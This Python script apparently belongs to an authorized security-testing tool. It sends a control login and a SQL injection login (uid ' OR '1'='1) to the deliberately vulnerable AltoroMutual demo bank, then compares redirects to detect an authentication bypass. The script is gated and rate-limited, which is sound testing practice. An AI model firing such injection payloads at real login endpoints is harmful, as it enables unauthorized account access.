"""Two POSTs on the demo bank's login endpoint: control, then one injection.

AltoroMutual's login is documented as SQL-injectable through the POST body
(`uid`/`passw`). A GET with a quote answers exactly like the control (302 to
index.jsp), so only the POST shape can settle it.

Evidence is the difference: a failed login redirects to index.jsp, a successful
one to the account area. Redirects are not followed, so Location is the signal.
"""
from __future__ import annotations

import html
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))
from app import mutation  # noqa: E402

BASE = "http://demo.testfire.net:8080"
LOGIN = BASE + "/login.jsp"
UA = "Udjat/1.2 (authorized verifier; two gated login POSTs)"
OUT = Path("labs/real-world/tf-r1")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


opener = urllib.request.build_opener(NoRedirect())


def get(url):
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    with opener.open(req, timeout=20) as r:
        return r.status, r.read(8000).decode("utf-8", "replace")


def post(label: str, body: dict) -> dict:
    data = urllib.parse.urlencode(body).encode()
    if not mutation.permit("POST", BASE + "/doLogin", data,
                           f"login SQLi {label}: POST /doLogin with uid={body['uid']!r}"):
        raise SystemExit("gate refused")
    req = urllib.request.Request(BASE + "/doLogin", data=data, method="POST",
                                 headers={"User-Agent": UA,
                                          "Content-Type": "application/x-www-form-urlencoded"})
    try:
        with opener.open(req, timeout=20) as r:
            status, headers, page = r.status, dict(r.headers), r.read(4000).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        status, headers, page = exc.code, dict(exc.headers or {}), exc.read(4000).decode("utf-8", "replace")
    finally:
        time.sleep(1.3)
    row = {"label": label, "uid": body["uid"], "status": status,
           "location": headers.get("Location") or headers.get("location") or "",
           "cookies": [c.split(";")[0].split("=")[0] for c in
                       (headers.get("Set-Cookie") or "").splitlines() if c],
           "len": len(page),
           "page": " ".join(re.sub(r"<[^>]+>", " ", page).split())[:160]}
    print(f"\n{label}: POST /doLogin uid={body['uid']!r} passw={body['passw']!r}")
    print(f"  -> {status} Location={row['location']!r} len={len(page)}")
    print(f"  page: {row['page']!r}")
    return row


status, page = get(LOGIN)
fields = re.findall(r"<input\b[^>]*>", page, re.I)
print(f"GET /login.jsp -> {status} len={len(page)}")
for tag in fields[:8]:
    print("  ", html.unescape(tag.strip())[:140])

rows = [
    post("control", {"uid": "udjat_probe", "passw": "udjat_probe"}),
    post("injection", {"uid": "' OR '1'='1", "passw": "x"}),
]
control, injection = rows
same = (control["status"] == injection["status"]
        and control["location"] == injection["location"])
report = {"login_get_status": status, "fields": fields[:8], "rows": rows,
          "identical": same,
          "verdict": ("no signal: injection and control answer identically"
                      if same else "login behaviour changed with the injection")}
print("\nVERDICT:", report["verdict"])
(OUT / "dologin-sqli.json").write_text(json.dumps(report, indent=2), encoding="utf-8")
